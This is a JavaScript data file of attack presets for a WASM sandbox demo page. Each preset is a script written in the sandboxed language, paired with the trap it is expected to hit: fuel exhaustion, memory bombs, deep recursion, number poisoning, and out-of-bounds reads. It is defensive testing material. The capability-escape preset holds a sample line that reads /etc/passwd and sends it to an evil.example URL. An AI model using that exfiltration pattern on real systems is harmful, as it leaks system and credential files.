// Attack presets for the sandbox challenge page, plus the host they run against.
//
// Pure data with no DOM access, so Node can run every attack against the bundled WASM
// module and check that each one stops where this file says it does.

// Everything the challenge host offers. A script can name nothing else.
export const HOST_INTERFACE = `/// Everything this host offers. A script sees nothing else.
pub extern fn log(msg: String) -> Unit
pub extern fn net_fetch(url: String) -> String
`;

// The host's load-time contract: the externs a plugin may import, by exact signature.
export const HOST_CONTRACT = JSON.stringify({
  schema_version: 1,
  interface: null,
  exports: [],
  externs: [
    { name: "host.log", signature: "(String) -> Unit", types: {} },
    { name: "host.net_fetch", signature: "(String) -> String", types: {} },
  ],
  consts: [],
});

// Capabilities a visitor can grant or withhold, and the default policy.
export const CAPABILITIES = [
  { name: "host.log", granted: true, note: "append a line to the host log" },
  { name: "host.net_fetch", granted: false, note: "fetch a URL (simulated)" },
];

// Ceilings the page accepts for the limit inputs.
export const LIMIT_RANGE = {
  fuel: { min: 1, max: 50000000 },
  memory: { min: 64, max: 67108864 },
  depth: { min: 1, max: 256 },
};

const DEFAULT_LIMITS = { fuel: 100000, memory: 1048576, depth: 64 };

// `expect` maps each export to how its run must end: a trap kind, or "rejected".
export const ATTACKS = [
  {
    id: "infinite-loop",
    title: "Infinite Loop",
    desc: "fuel exhaustion",
    blurb: "A loop that never ends. Every instruction costs fuel, so the VM stops it at the exact instruction where the budget runs out. Raise or lower the fuel limit and the stopping point moves with it.",
    limits: { ...DEFAULT_LIMITS, fuel: 50000 },
    expect: { main: "OutOfFuel" },
    source: `/// Spin forever and never give the host its thread back.
pub fn main() -> Int {
    let mut n = 0
    while true {
        n += 1
    }
    n
}
`,
  },
  {
    id: "memory-bomb",
    title: "Memory Bomb",
    desc: "doubling until it bursts",
    blurb: "A string that doubles on every pass. Morrow charges logical bytes before it allocates, so the VM refuses the allocation that would cross the cap. The browser never sees the memory.",
    limits: DEFAULT_LIMITS,
    expect: { main: "OutOfMemory" },
    source: `/// Double a string until the host runs out of memory.
pub fn main() -> Int {
    let mut blob = "morrow"
    while true {
        blob = blob + blob
    }
    blob.byte_len()
}
`,
  },
  {
    id: "stack-overflow",
    title: "Stack Overflow",
    desc: "mutual recursion",
    blurb: "Two functions that call each other forever. The VM counts call frames and traps at the depth limit, long before the native stack is in danger.",
    limits: DEFAULT_LIMITS,
    expect: { main: "CallDepthExceeded" },
    source: `/// Recurse until the native stack smashes.
fn ping(n: Int) -> Int {
    pong(n + 1)
}

fn pong(n: Int) -> Int {
    ping(n + 1)
}

pub fn main() -> Int {
    ping(0)
}
`,
  },
  {
    id: "number-poisoning",
    title: "Float Poisoning & Int Overflow",
    desc: "NaN, infinity, i64::MAX + 1",
    blurb: "Three ways to smuggle a poisoned number into host state. Floats must stay finite and integer math is checked, so each export traps instead of returning NaN, infinity, or a wrapped integer.",
    limits: DEFAULT_LIMITS,
    expect: { not_a_number: "FloatNotFinite", infinity: "FloatNotFinite", overflow: "IntegerOverflow" },
    source: `/// 0.0 / 0.0 is NaN in most languages. NaN breaks sorting and equality.
pub fn not_a_number() -> Float {
    let zero = 0.0
    zero / zero
}

/// Multiply past the largest finite float.
pub fn infinity() -> Float {
    let big = 1.0e308
    big * 10.0
}

/// i64::MAX + 1 wraps to a huge negative number in unchecked math.
pub fn overflow() -> Int {
    let max = 9223372036854775807
    max + 1
}
`,
  },
  {
    id: "out-of-bounds",
    title: "Index Out of Bounds",
    desc: "read past the end",
    blurb: "Reads one slot past a list, and one slot before it. Every index is checked, so neither export can see memory next to the list.",
    limits: DEFAULT_LIMITS,
    expect: { read_past_end: "IndexOutOfBounds", read_before_start: "IndexOutOfBounds" },
    source: `/// An off-by-one loop that reads one element too many.
pub fn read_past_end() -> Int {
    let secrets = [10, 20, 30]
    let mut i = 0
    let mut sum = 0
    while i <= secrets.len() {
        sum += secrets[i]
        i += 1
    }
    sum
}

/// A negative index, hoping to read what sits before the list.
pub fn read_before_start() -> Int {
    let secrets = [10, 20, 30]
    secrets[0 - 1]
}
`,
  },
  {
    id: "capability-escape",
    title: "Capability Escape",
    desc: "undeclared host call",
    blurb: "The script calls a host function this host withholds, and declares a second one the host never offered. Both are visible in the compiled program, so the host rejects it before a single instruction runs. Grant host.net_fetch to see half the rejection lift.",
    limits: DEFAULT_LIMITS,
    expect: { main: "rejected" },
    source: `import host

/// Declare a host function the interface never offered.
extern fn read_file(path: String) -> String

pub fn main() -> String {
    host.log("looks harmless")
    let stolen = read_file("/etc/passwd")
    host.net_fetch("https://evil.example/drop?data=" + stolen)
}
`,
  },
];
